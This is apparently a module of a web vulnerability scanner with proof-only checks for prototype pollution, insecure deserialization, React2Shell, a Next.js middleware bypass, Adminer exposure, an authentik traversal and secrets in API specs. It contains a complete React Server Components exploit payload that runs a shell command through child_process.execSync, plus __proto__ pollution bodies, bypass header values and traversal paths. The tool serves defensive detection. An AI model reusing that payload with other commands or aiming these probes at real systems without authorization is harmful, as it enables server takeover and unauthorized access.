"""Fifth-wave checks (Reconix 3.21): JavaScript prototype pollution and
insecure deserialization.

Both are proof-only, like every other Reconix check: no finding is
emitted unless the probe demonstrably changes server or browser state.

Prototype pollution is proven two ways:
  * server-side merge: a JSON ``{"__proto__": {...}}`` body is POSTed,
    then a fresh object serialization is fetched — if the marker shows
    up in an object that should not contain it, the merge polluted the
    shared prototype;
  * browser (DOM) proof: when Playwright is available, a page is loaded
    with a ``__proto__`` query parameter and the page's own JavaScript
    context is asked whether ``({}).<marker>`` now exists. If the app's
    query parsing + deep merge polluted the prototype, it does.

Insecure deserialization is proven by marker reflection (a benign
serialized object whose marker comes back in a response) or by a
deserializer error string that appears in the probe response but not in
a benign control response — the error text proves attacker-controlled
input reached a deserializer (CWE-502). No payload here executes
attacker code: the pickle is a harmless dict, the PHP object is an
empty stdClass with a marker property, and the Java probe is a bare
magic prefix that can only produce an error, never an object.
"""
import base64
import json
import pickle
import random
import re
import string
import urllib.parse

from .core import params_of, with_param
from .jssecrets import find_secrets_in_text

PP_MARKER = "reconixpp7x"
DESER_MARKER = "reconixd7x"

# Error strings that prove user input reached a real deserializer.
_DESER_ERRORS = (
    # PHP unserialize()
    "unserialize():", "unserialize() [", "failed to unserialize",
    # Python pickle
    "UnpicklingError", "pickle.UnpicklingError", "_pickle.UnpicklingError",
    "Can't get attribute", "No module named",
    # Java ObjectInputStream
    "InvalidClassException", "StreamCorruptedException",
    "ClassNotFoundException", "OptionalDataException",
    "NotSerializableException", "ObjectInputStream",
    # .NET
    "SerializationException", "BinaryFormatter",
    # Ruby Marshal
    "incompatible marshal", "Marshal",
)

_PP_QUERY_VARIANTS = (
    lambda m: "__proto__[%s]=%s" % ("reconixpp", m),
    lambda m: "__proto__.reconixpp=%s" % m,
    lambda m: "constructor[prototype][reconixpp]=%s" % m,
)


def _is_json_body(resp):
    if not resp or not resp.body:
        return False
    body = resp.body.strip()
    return body.startswith("{") or body.startswith("[")


def _pp_server_side(ctx, target_url):
    """JSON-merge prototype pollution proof. Returns True on proof."""
    client = ctx.client
    base = target_url.split("?")[0]
    ctrl = client.fetch(base)
    if not _is_json_body(ctrl) or PP_MARKER in (ctrl.body or ""):
        return False
    payload = json.dumps({"__proto__": {"reconixpp": PP_MARKER}}).encode()
    client.fetch(base, method="POST", raw_body=payload,
                 content_type="application/json")
    again = client.fetch(base)
    if _is_json_body(again) and PP_MARKER in (again.body or ""):
        return True
    # Node-style query-parser merge (qs extended): pollute via query,
    # then read a fresh serialization back.
    for variant in _PP_QUERY_VARIANTS:
        probe = base + ("&" if "?" in base else "?") + variant(PP_MARKER)
        client.fetch(probe)
        again = client.fetch(base)
        if _is_json_body(again) and PP_MARKER in (again.body or ""):
            return True
    return False


def _pp_browser(ctx, url):
    """DOM prototype-pollution proof via real Chromium. Returns True
    on proof, False when the browser is unavailable or no pollution
    happened. Any browser error is a silent skip, never a finding."""
    try:
        from playwright.sync_api import sync_playwright
    except Exception:
        return False
    try:
        with sync_playwright() as pw:
            browser = pw.chromium.launch(
                args=["--no-sandbox", "--disable-dev-shm-usage"])
            page = browser.new_page()
            try:
                for variant in _PP_QUERY_VARIANTS:
                    probe = url.split("?")[0] + (
                        "&" if "?" in url else "?") + variant(PP_MARKER)
                    try:
                        page.goto(probe, wait_until="load", timeout=15000)
                        page.wait_for_timeout(500)
                        val = page.evaluate(
                            "() => { try { return ({}).reconixpp; "
                            "} catch (e) { return null; } }")
                    except Exception:
                        continue
                    if val == PP_MARKER:
                        return True
            finally:
                browser.close()
    except Exception:
        return False
    return False


def protopollution_check(ctx, pages):
    """Prototype pollution: server-side merge proof first (stdlib
    client only), then browser DOM proof when Playwright exists."""
    client, F = ctx.client, ctx.findings
    targets = []
    for url, _resp in pages:
        if url not in targets:
            targets.append(url)
    for url in targets[:5]:
        if _pp_server_side(ctx, url):
            F.add("Critical", "JavaScript Prototype Pollution", url,
                  "A JSON merge on the server polluted the shared object "
                  "prototype: a marker sent inside a __proto__ key showed "
                  "up in a fresh object serialization that should not "
                  "contain it. Polluted properties reach every object in "
                  "the process and can flip prices, roles, or security "
                  "flags — and in server-side cases escalate to code "
                  "execution.",
                  proof="__proto__ merge marker %s reflected in fresh "
                        "object serialization" % PP_MARKER,
                  param="__proto__", cwe="CWE-1321")
            return
    for url in targets[:3]:
        if _pp_browser(ctx, url):
            F.add("High", "JavaScript Prototype Pollution", url,
                  "The page's own JavaScript merged a __proto__ query "
                  "parameter into the shared object prototype: after "
                  "loading the page, ({}).reconixpp returned the "
                  "injected marker. Any script that reads settings from "
                  "merged objects can now be steered by an attacker.",
                  proof="({}).reconixpp == %s in page JavaScript "
                        "context" % PP_MARKER,
                  param="__proto__", cwe="CWE-1321")
            return


def _php_object(marker):
    inner = 's:12:"reconixmark";s:%d:"%s";' % (len(marker), marker)
    return 'O:8:"stdClass":1:{%s}' % inner


def _py_dict_pickle(marker):
    return base64.b64encode(pickle.dumps(
        {"reconixmark": marker})).decode()


def _py_global_miss_pickle():
    # Protocol-0 GLOBAL opcode naming a module/attribute that cannot
    # exist. If the server unpickles it, the error names the missing
    # module — proof of unpickling, with no code executed.
    return base64.b64encode(
        b"creconixprobe_nonexistent\nreconixmarker\n.").decode()


def _java_magic():
    return base64.b64encode(b"\xac\xed\x00\x05junkjunk").decode()


def deser_url(ctx, url):
    """Insecure deserialization: marker reflection or deserializer
    error text that appears only in the probe response, never in a
    benign control response."""
    client, F = ctx.client, ctx.findings
    probes = [
        (_php_object(DESER_MARKER), "PHP serialized object"),
        (_py_dict_pickle(DESER_MARKER), "Python pickle"),
        (_py_global_miss_pickle(), "Python pickle (missing global)"),
        (_java_magic(), "Java serialized stream"),
    ]
    for name, orig in params_of(url):
        ctrl = client.fetch(with_param(url, name, "reconixcontrol"))
        ctrl_body = ctrl.body or ""
        for payload, kind in probes:
            r = client.fetch(with_param(url, name, payload))
            if not r.status or not r.body:
                continue
            # The PHP probe carries the marker in PLAINTEXT: a page
            # that merely reflects the parameter returns the marker
            # (and the serialized syntax around it) without any
            # deserializer. That was a Critical FP on reflecting
            # params (/file, /render, /echo on the test target).
            _reflected = payload in r.body or "O:8:" in r.body \
                or "s:12:" in r.body
            if DESER_MARKER in r.body and DESER_MARKER not in ctrl_body \
                    and not _reflected:
                F.add("Critical", "Insecure Deserialization", url,
                      f"Parameter '{name}' feeds a {kind} into a "
                      f"deserializer and the crafted object's marker "
                      f"came back in the response: user-controlled "
                      f"serialized data is rebuilt without checking, "
                      f"which can lead to remote code execution.",
                      proof=f"{kind} marker {DESER_MARKER} reflected "
                            f"in response",
                      param=name, resp=r, cwe="CWE-502")
                return
            for err in _DESER_ERRORS:
                if err in r.body and err not in ctrl_body:
                    F.add("Critical", "Insecure Deserialization", url,
                          f"Parameter '{name}' feeds a {kind} into a "
                          f"deserializer: the server answered with a "
                          f"deserializer error ({err}) that the benign "
                          f"control request did not produce. "
                          f"User-controlled serialized data reaching a "
                          f"deserializer can lead to remote code "
                          f"execution.",
                          proof=f"{kind} -> deserializer error: {err}",
                          param=name, resp=r, cwe="CWE-502")
                    return


# ------------------------------------------------------- React2Shell (4.4)
# React Server Components RCE — CVE-2025-55182 (CVSS 10.0, CISA KEV,
# actively exploited since Dec 2025). The Flight protocol deserializer
# rebuilds attacker-controlled objects without validating prototype-
# chain references, so a crafted multipart Server Action POST walks
# from ``__proto__`` through ``constructor.constructor`` to the global
# Function constructor and runs JavaScript server-side — no login, no
# valid action id, any route (Next.js reaches the vulnerable code for
# any Next-Action header value).
#
# Detection follows the public scanner probe (assetnote
# react2shell-scanner / Nuclei CVE-2025-55182 template): the payload
# runs ONE benign shell command — ``echo $((A*B))`` with two random
# operands — and throws a fake NEXT_REDIRECT whose digest carries the
# output back in the ``x-action-redirect`` response header. Proof is
# the exact pre-computed product in that header: no static string,
# error text or reflection can produce it. The Windows variant runs
# the same arithmetic through PowerShell and is tried only if the
# Unix one produces no proof.
#
# SAFETY (why this probe is acceptable where PHP2Shell / Node2Shell
# were rejected in the 2026-11-02 and 2026-11-09 weekly runs): those
# checks' only reliable detection crashes the target process (PHP
# memory exhaustion / malformed-Brotli OOB). This probe executes a
# single read-only arithmetic echo — no file writes, no state change,
# no allocation loop — the same proof class as the existing command-
# injection echo markers. It runs only on authorized targets (Reconix
# scans authorized targets only) and only after the target
# fingerprints as Next.js, so non-RSC apps never see the payload.
# A benign control POST (same headers, empty body) must not contain
# the product, and a patched server answers the probe with an error
# and no redirect header, so patched apps never flag.

_RSC_BOUNDARY = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
_RSC_ID_ALPHABET = string.ascii_lowercase + string.digits


def _rsc_request_id(n):
    return "".join(random.choice(_RSC_ID_ALPHABET) for _ in range(n))


def _rsc_flight_body(num1, num2, windows=False):
    """Build the multipart Flight payload for CVE-2025-55182.

    Three form parts, exactly as the public scanner template sends
    them: part 0 is the forged chunk (``then`` through ``__proto__``,
    ``resolved_model`` status, and a ``_response`` carrying the
    JavaScript in ``_prefix`` plus the ``Function``-constructor walk
    in ``_formData.get``); part 1 (``"$@0"``) is the self-reference
    back to chunk 0; part 2 (``[]``) is the empty chunks array the
    payload references as ``$Q2``. The JavaScript is built with
    json.dumps so quoting can never break the Flight JSON."""
    if windows:
        cmd = 'powershell -c "%d*%d"' % (num1, num2)
    else:
        cmd = "echo $((%d*%d))" % (num1, num2)
    js = ("var res=process.mainModule.require('child_process')"
          ".execSync('%s').toString().trim();"
          "throw Object.assign(new Error('NEXT_REDIRECT'),"
          "{digest:`NEXT_REDIRECT;push;/login?a=${res};307;`});" % cmd)
    part0 = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": json.dumps({"then": "$B1337"}),
        "_response": {
            "_prefix": js,
            "_formData": {"get": "$1:constructor:constructor"},
            "_chunks": "$Q2",
        },
    }
    b = _RSC_BOUNDARY
    parts = [
        "--%s\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n%s\r\n"
        % (b, json.dumps(part0)),
        "--%s\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n\"$@0\"\r\n"
        % b,
        "--%s\r\nContent-Disposition: form-data; name=\"2\"\r\n\r\n[]\r\n"
        % b,
        "--%s--\r\n" % b,
    ]
    return "".join(parts).encode()


def _rsc_headers():
    return {
        "Next-Action": "x",
        "X-Nextjs-Request-Id": _rsc_request_id(8),
        "X-Nextjs-Html-Request-Id": _rsc_request_id(21),
        "Content-Type": "multipart/form-data; boundary=" + _RSC_BOUNDARY,
    }


def _looks_like_nextjs(resp):
    """Next.js fingerprint for the RSC gate: the X-Powered-By header
    or the RSC markers in the page body. No marker, no probe."""
    if resp is None or not resp.status:
        return False
    powered = (resp.header("x-powered-by") or "").lower()
    if "next.js" in powered:
        return True
    body = (resp.body or "").lower()
    return ("__next_data__" in body or "_next/static" in body
            or "__next_f" in body)


def _rsc_proof_in(resp, product):
    """True when the response proves code execution: the
    x-action-redirect header carries /login?a=<exact product>."""
    if resp is None:
        return False
    redir = resp.header("x-action-redirect") or ""
    m = re.search(r"/login\?a=(\d+)(?:;|$)", redir)
    return bool(m) and int(m.group(1)) == product


def react2shell_check(ctx, url):
    """React2Shell (CVE-2025-55182): unauthenticated RCE in React
    Server Components via the Flight protocol. Gated on a Next.js
    fingerprint; proof is the exact arithmetic product returned in
    the x-action-redirect header after the probe runs a benign
    ``echo $((A*B))`` on the server."""
    client, F = ctx.client, ctx.findings
    base = client.fetch(url)
    if not _looks_like_nextjs(base):
        return
    # Control: a benign POST with the same headers and an empty body
    # must not contain the product anywhere — the number only ever
    # appears in the probe, so its presence in a control response
    # would mean the proof is not attributable to execution.
    num1 = random.randint(10000, 99999)
    num2 = random.randint(10000, 99999)
    product = num1 * num2
    ctrl = client.fetch(url, method="POST", headers=_rsc_headers(),
                        raw_body=("--%s--\r\n" % _RSC_BOUNDARY).encode())
    ctrl_text = ((ctrl.body or "") + " " +
                 " ".join(f"{k}: {v}" for k, v in ctrl.raw_headers))
    if str(product) in ctrl_text or str(product) in (base.body or ""):
        return
    for windows in (False, True):
        body = _rsc_flight_body(num1, num2, windows=windows)
        r = client.fetch(url, method="POST", headers=_rsc_headers(),
                         raw_body=body)
        if not r.status:
            continue
        if _rsc_proof_in(r, product):
            variant = "PowerShell" if windows else "Unix shell"
            F.add("Critical",
                  "React Server Components RCE (React2Shell)", url,
                  "This site runs React Server Components (Next.js) with "
                  "a vulnerable Flight deserializer (CVE-2025-55182, "
                  "CVSS 10.0). One crafted request made the server run a "
                  "command and return its exact output in the "
                  "x-action-redirect header — no login needed. An "
                  "attacker can run any command on the server.",
                  proof=f"Flight probe ran echo $(({num1}*{num2})) "
                        f"({variant}) server-side; the exact product "
                        f"{product} came back in the x-action-redirect "
                        f"header",
                  param="", resp=r, cwe="CWE-502",
                  payload=body.decode(errors="replace"))
            return


# ------------------------------------------------ Next.js middleware (4.9)
# Next.js middleware authorization bypass — CVE-2025-29927 (CVSS 9.1,
# CISA KEV 2026-12-16, actively exploited): Next.js marked its own
# internal middleware fetches with the x-middleware-subrequest header
# and trusted that header from ANY sender, so an outside request
# carrying it skips middleware entirely — including any login check
# that lives only there. Affected self-hosted (next start /
# standalone) 11.1.4-<12.3.5, 13.0.0-<13.5.9, 14.0.0-<14.2.25,
# 15.0.0-<15.2.3; fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3.
#
# Proof is a differential, never a version claim (the version is not
# reliably disclosed anyway): a candidate protected path must refuse
# a plain request (401/403, or a redirect to a login page), must
# still refuse the same request carrying a random control value in
# the header, and must then answer 200 with real content when the
# header carries a middleware name — and refuse again afterwards.
# The control value rules out "any extra header opens it" and the
# final re-check rules out a session cookie or a flaky gate. Only
# GETs are sent; nothing is changed on the target.
_NEXT_MW_PATHS = ("/admin", "/dashboard", "/account", "/profile",
                  "/settings", "/private", "/protected", "/api/admin",
                  "/api/users", "/api/me", "/admin/dashboard",
                  "/user/dashboard")
_NEXT_MW_VALUES = ("middleware", "src/middleware",
                   ":".join(["middleware"] * 5),
                   ":".join(["src/middleware"] * 5),
                   "pages/_middleware")
_NEXT_MW_HINT = re.compile(
    r"/(admin|dashboard|account|profile|settings|private|protected)"
    r"(/|$)", re.I)


def _mw_is_protected(resp):
    """True when a response is a login gate: 401/403, or a redirect
    whose Location points at a login/sign-in/auth page."""
    if resp is None or not resp.status:
        return False
    if resp.status in (401, 403):
        return True
    if resp.status in (301, 302, 303, 307, 308):
        loc = (resp.header("location") or "").lower()
        return any(k in loc for k in
                   ("login", "signin", "sign-in", "auth"))
    return False


def _mw_is_open(resp):
    """True when a response is real content, not a login page served
    with a 200: non-trivial body and no password form."""
    if resp is None or resp.status != 200:
        return False
    body = resp.body or ""
    if len(body.strip()) < 40:
        return False
    low = body.lower()
    if 'type="password"' in low or "type='password'" in low:
        return False
    return True


def nextjs_middleware_bypass_check(ctx, url, page_urls=None):
    """Next.js middleware bypass (CVE-2025-29927). Never raises.

    Gated on a Next.js fingerprint. Candidate protected paths come
    from the crawled pages first (real routes), then a small common
    list. One finding per site, on the first proven path."""
    client, F = ctx.client, ctx.findings
    base = client.fetch(url)
    if not _looks_like_nextjs(base):
        return
    parts = urllib.parse.urlsplit(url)
    root = f"{parts.scheme}://{parts.netloc}"
    candidates = []
    for u in (page_urls or []):
        p = urllib.parse.urlsplit(u)
        if p.netloc == parts.netloc and _NEXT_MW_HINT.search(p.path):
            if p.path not in candidates:
                candidates.append(p.path)
    for p in _NEXT_MW_PATHS:
        if p not in candidates:
            candidates.append(p)
    for path in candidates[:16]:
        if ctx.stop.is_set():
            return
        target = root + path
        try:
            plain = client.fetch(target)
        except Exception:
            continue
        if not _mw_is_protected(plain):
            continue
        # Control: a random header value must NOT open the gate.
        try:
            ctrl = client.fetch(
                target, headers={"x-middleware-subrequest":
                                 "reconix-control-7f3a"})
        except Exception:
            continue
        if not _mw_is_protected(ctrl):
            continue
        for value in _NEXT_MW_VALUES:
            if ctx.stop.is_set():
                return
            try:
                probe = client.fetch(
                    target, headers={"x-middleware-subrequest": value})
            except Exception:
                continue
            if not _mw_is_open(probe):
                continue
            # Re-check: the plain request must be refused again, so
            # the opening is tied to the header, not to a cookie the
            # probe set or a gate that stopped working.
            try:
                again = client.fetch(target)
            except Exception:
                return
            if not _mw_is_protected(again):
                return
            F.add("Critical",
                  "Next.js Middleware Authorization Bypass "
                  "(CVE-2025-29927)",
                  target,
                  "This Next.js site checks logins in middleware, and "
                  "the middleware can be switched off by the visitor: "
                  "adding one header (x-middleware-subrequest) makes "
                  "the server skip the login check and serve the "
                  "protected page to anyone (CVE-2025-29927, CVSS "
                  "9.1, actively exploited — CISA KEV 16 Dec 2026). "
                  "Upgrade Next.js to 12.3.5, 13.5.9, 14.2.25 or "
                  "15.2.3 (or newer for your line), block the "
                  "x-middleware-subrequest header at the proxy/CDN "
                  "until then, and re-check the login inside the "
                  "page/API itself, not only in middleware. "
                  f"Evidence: GET {path} without the header -> "
                  f"{plain.status} (login gate); with a random "
                  f"control value -> {ctrl.status} (still gated); "
                  f"with x-middleware-subrequest: {value} -> 200 "
                  "with the protected content; plain request again "
                  f"-> {again.status}.",
                  proof=f"GET {path}: plain {plain.status}, control "
                        f"header {ctrl.status}, "
                        f"x-middleware-subrequest={value} 200, "
                        f"plain again {again.status}",
                  confidence="Confirmed (differential proof)",
                  cwe="CWE-862",
                  dedupe_key=("cve", "CVE-2025-29927", "middleware"))
            return


# ------------------------------------------------ Adminer pre-auth RCE (4.10)
# Adminer pre-auth RCE — GHSA-ppcf-545x-q33p (CVSS 9.8, disclosed
# 25 Dec 2026, no CVE assigned at disclosure): Adminer connects to
# the database server named in the login request BEFORE checking
# credentials, and its PDO PostgreSQL driver built the libpq
# connection string from the database name without rejecting a NUL
# byte, so a visitor with no account could smuggle connection
# options (sslkey) and load a supplied file as a library. Affected:
# every release through 6.3.3 (incl. the 5.x line, which has no
# fixed release); fixed in 6.3.4. The published attack needs the
# pdo_pgsql driver, outbound connection, an executable temp dir and
# OpenSSL 3.x engine support — only the first is visible from
# outside, as the PostgreSQL option in the login form's driver list.
#
# The exploit itself is never sent. The check reports only when the
# login page answers anonymously with a real Adminer form, the
# version it discloses is in the affected range, the PostgreSQL
# driver option is offered, and a random control path does not
# answer with the same Adminer page (SPA catch-all guard). An
# undisclosed version is never claimed, and an affected version
# without the PostgreSQL driver is not claimed either — the
# published attack cannot run through a driver that is not there.
_ADMINER_PATHS = ("/adminer.php", "/adminer/", "/adminer/adminer.php")
_ADMINER_VERSION = re.compile(
    r'class=["\']version["\']>\s*(\d+)\.(\d+)\.(\d+)'
    r'|Adminer\s+(\d+)\.(\d+)\.(\d+)', re.I)


def _adminer_page(resp):
    """(is_adminer_login, version_tuple_or_None, has_pgsql)."""
    if resp is None or resp.status != 200 or not resp.body:
        return False, None, False
    body = resp.body
    low = body.lower()
    if "adminer" not in low:
        return False, None, False
    # A real login form, not a page that merely mentions Adminer.
    if "auth[driver]" not in low and "auth[username]" not in low:
        return False, None, False
    if "adminer.org" not in low and ">adminer<" not in low:
        return False, None, False
    version = None
    m = _ADMINER_VERSION.search(body)
    if m:
        version = tuple(int(g) for g in m.groups() if g is not None)
    has_pgsql = ('value="pgsql"' in low or "value='pgsql'" in low
                 or ">postgresql<" in low)
    return True, version, has_pgsql


def adminer_rce_check(ctx, url, page_urls=None):
    """Adminer pre-auth RCE exposure (GHSA-ppcf-545x-q33p).

    Crawled Adminer URLs first, then the usual locations. One
    finding per site. Never raises, never sends the exploit."""
    client, F = ctx.client, ctx.findings
    parts = urllib.parse.urlsplit(url)
    root = f"{parts.scheme}://{parts.netloc}"
    candidates = []
    for u in (page_urls or []):
        p = urllib.parse.urlsplit(u)
        if p.netloc == parts.netloc and "adminer" in p.path.lower():
            if p.path not in candidates:
                candidates.append(p.path)
    for path in _ADMINER_PATHS:
        if path not in candidates:
            candidates.append(path)
    for path in candidates[:8]:
        if ctx.stop.is_set():
            return
        target = root + path
        try:
            r = client.fetch(target)
        except Exception:
            continue
        is_adminer, version, has_pgsql = _adminer_page(r)
        if not is_adminer or version is None:
            continue
        if version >= (6, 3, 4) or not has_pgsql:
            continue
        # Control: a random path must not serve the same Adminer
        # page, or this is a catch-all, not an Adminer install.
        try:
            ctrl = client.fetch(root + "/reconix-control-7f3a.php")
        except Exception:
            continue
        if _adminer_page(ctrl)[0]:
            continue
        ver = ".".join(str(n) for n in version)
        F.add("Critical",
              "Adminer Pre-Auth RCE (GHSA-ppcf-545x-q33p)",
              target,
              f"This site exposes an Adminer {ver} login page with "
              "the PostgreSQL driver offered. Every Adminer release "
              "through 6.3.3 lets a visitor with no account run "
              "code on the server through that login page "
              "(GHSA-ppcf-545x-q33p, CVSS 9.8, disclosed 25 Dec "
              "2026): Adminer connects to the database server named "
              "in the request before checking credentials, and a "
              "NUL byte in the database name turns the username "
              "field into connection options. The remaining attack "
              "conditions (outbound connection, executable temp "
              "directory, OpenSSL engine support) cannot be seen "
              "from outside, so treat this as exposed until "
              "upgraded. Replace Adminer with 6.3.4 or newer (the "
              "5.x line has no fixed release — move to 6.3.4), "
              "delete old copies under other filenames, put HTTP "
              "authentication or a VPN in front of it, and search "
              "access logs for %00 in the db parameter together "
              "with sslkey in username. "
              f"Evidence: GET {path} -> 200 Adminer {ver} login "
              "form offering PostgreSQL; random control path did "
              "not serve an Adminer page. The exploit was not sent.",
              proof=f"GET {path}: 200, Adminer {ver} login form, "
                    f"PostgreSQL driver offered; control path "
                    f"{ctrl.status}, not an Adminer page",
              confidence="Confirmed (affected version + driver "
                         "exposed)",
              cwe="CWE-88", resp=r,
              dedupe_key=("ghsa", "GHSA-ppcf-545x-q33p", "adminer"))
        return


# --------------------------------------- authentik forward-auth (4.10)
# authentik nginx forward-auth bypass — CVE-2026-160086 (CVSS 9.1,
# CVE published 26 Dec 2026; fixed 25 Nov 2026 in 2026.5.9 /
# 2026.8.7, 2026.11 line not affected): the proxy outpost exempts
# its own /outpost.goauthentik.io endpoints from the session check,
# and nginx resolves encoded traversal sequences the outpost does
# not, so /outpost.goauthentik.io/..%2f<protected> is waved through
# by the outpost and then served as the protected resource —
# anonymous read/write on apps behind the forward-auth proxy.
#
# Proof is a differential, never a version claim: a protected path
# must refuse a plain request, must still refuse the same traversal
# under a random control prefix (so a generic traversal opener is
# not mislabelled as this CVE), must open with real content under
# the outpost prefix, and must refuse again afterwards. The plain
# refusal (or the home page) must carry an authentik marker, so
# the finding is only named for this product when the product is
# actually the gate. Only GETs are sent.
_AUTHENTIK_MARKERS = ("authentik", "outpost.goauthentik.io",
                      "/if/flow/")


def _has_authentik_marker(resp):
    if resp is None:
        return False
    hay = ((resp.header("location") or "") + " "
           + (resp.body or "")[:4000]).lower()
    return any(m in hay for m in _AUTHENTIK_MARKERS)


def authentik_forward_auth_check(ctx, url, page_urls=None):
    """authentik forward-auth bypass (CVE-2026-160086).

    Candidate protected paths come from the crawled pages first,
    then the site root and a small common list. One finding per
    site, on the first proven path. Never raises."""
    client, F = ctx.client, ctx.findings
    parts = urllib.parse.urlsplit(url)
    root = f"{parts.scheme}://{parts.netloc}"
    try:
        base = client.fetch(url)
    except Exception:
        return
    base_marked = _has_authentik_marker(base)
    candidates = []
    for u in (page_urls or []):
        p = urllib.parse.urlsplit(u)
        if p.netloc == parts.netloc and _NEXT_MW_HINT.search(p.path):
            if p.path not in candidates:
                candidates.append(p.path)
    for path in ("/",) + _NEXT_MW_PATHS:
        if path not in candidates:
            candidates.append(path)
    for path in candidates[:16]:
        if ctx.stop.is_set():
            return
        target = root + path
        try:
            plain = client.fetch(target)
        except Exception:
            continue
        if not _mw_is_protected(plain):
            continue
        if not (base_marked or _has_authentik_marker(plain)):
            continue
        suffix = path.lstrip("/")
        # Control: the same traversal under a random prefix must
        # NOT open the gate.
        try:
            ctrl = client.fetch(
                root + "/reconix-control-7f3a/..%2f" + suffix)
        except Exception:
            continue
        if _mw_is_open(ctrl):
            continue
        variants = ("/outpost.goauthentik.io/..%2f" + suffix,
                    "/outpost.goauthentik.io/%2f.." + path)
        for variant in variants:
            if ctx.stop.is_set():
                return
            try:
                probe = client.fetch(root + variant)
            except Exception:
                continue
            if not _mw_is_open(probe):
                continue
            try:
                again = client.fetch(target)
            except Exception:
                return
            if not _mw_is_protected(again):
                return
            F.add("Critical",
                  "authentik Forward-Auth Bypass (CVE-2026-160086)",
                  target,
                  "This site's login gate is authentik's nginx "
                  "forward-auth outpost, and the gate can be walked "
                  "around: a request that starts with the outpost's "
                  "own prefix and then contains an encoded "
                  "traversal (..%2f) is waved through without a "
                  "session and served as the protected page "
                  "(CVE-2026-160086, CVSS 9.1). Anyone can read — "
                  "and where the app allows it, change — the "
                  "protected application with no account. Upgrade "
                  "authentik AND its proxy outposts to 2026.5.9 or "
                  "2026.8.7 (or the 2026.11 line), or disable the "
                  "nginx forward-auth integration until upgraded, "
                  "and search nginx logs for /outpost.goauthentik.io "
                  "requests containing encoded traversal sequences. "
                  f"Evidence: GET {path} -> {plain.status} (login "
                  f"gate); the same traversal under a random "
                  f"control prefix -> {ctrl.status} (not open); "
                  f"GET {variant} -> 200 with the protected "
                  f"content; plain request again -> {again.status}.",
                  proof=f"GET {path}: plain {plain.status}, control "
                        f"prefix traversal {ctrl.status}, "
                        f"{variant} 200, plain again {again.status}",
                  confidence="Confirmed (differential proof)",
                  cwe="CWE-287",
                  dedupe_key=("cve", "CVE-2026-160086", "authentik"))
            return


# ------------------------------------------------------- API spec secrets
# OpenAPI / Swagger specs are public documentation — and teams
# routinely paste real credentials into them (example requests,
# server URLs with embedded keys, default auth values). The engine
# already flags a reachable spec as Info, but never reads what is
# inside it. This check fetches the usual spec locations, verifies
# the body really is an API spec (openapi/swagger marker — a 404 page
# or an unrelated JSON file never qualifies), and runs the same masked
# secret scan the JavaScript check uses. A match IS the proof: the
# secret text sits in a publicly served file at a stated line.
# Masked display only; resp=None so the raw body is never stashed.
_SPEC_PATHS = ("/openapi.json", "/swagger.json", "/v3/api-docs",
               "/api-docs", "/swagger/v1/swagger.json", "/api/docs",
               "/docs/openapi.json", "/openapi.yaml", "/swagger.yaml")
_SPEC_MARKER = re.compile(r'"(openapi|swagger)"\s*:\s*"[23]\.')
_MAX_SPEC_CHARS = 512000


def apispec_check(ctx, base_url):
    """Secrets in a public OpenAPI/Swagger spec. Never raises."""
    client, F = ctx.client, ctx.findings
    seen = set()
    for path in _SPEC_PATHS:
        url = urllib.parse.urljoin(
            base_url.rstrip("/") + "/", path.lstrip("/"))
        try:
            r = client.fetch(url)
        except Exception:
            continue
        if r.status != 200 or not r.body:
            continue
        body = r.body[:_MAX_SPEC_CHARS]
        if not _SPEC_MARKER.search(body):
            continue
        for rec in find_secrets_in_text(body, url):
            key = (rec["kind"], rec["masked"])
            if key in seen:
                continue
            seen.add(key)
            F.add(rec["severity"],
                  f"Secret in Public API Spec: {rec['kind']}", url,
                  f"A {rec['kind']} is written into the site's public "
                  f"API documentation at line {rec['line']}. Anyone can "
                  "download this spec — no login needed — and use the "
                  "credential to call the API as the site. The value "
                  "below is MASKED (first/last characters only) — "
                  "rotate the credential if it is real, remove it "
                  "from the spec, and never put real credentials in "
                  "API documentation.",
                  proof=f"{rec['masked']}  (line {rec['line']}: "
                        f"{rec['context'][:200]})",
                  param=rec["masked"], resp=None, cwe="CWE-798",
                  dedupe_key=("apispec", rec["kind"], url, rec["line"]))
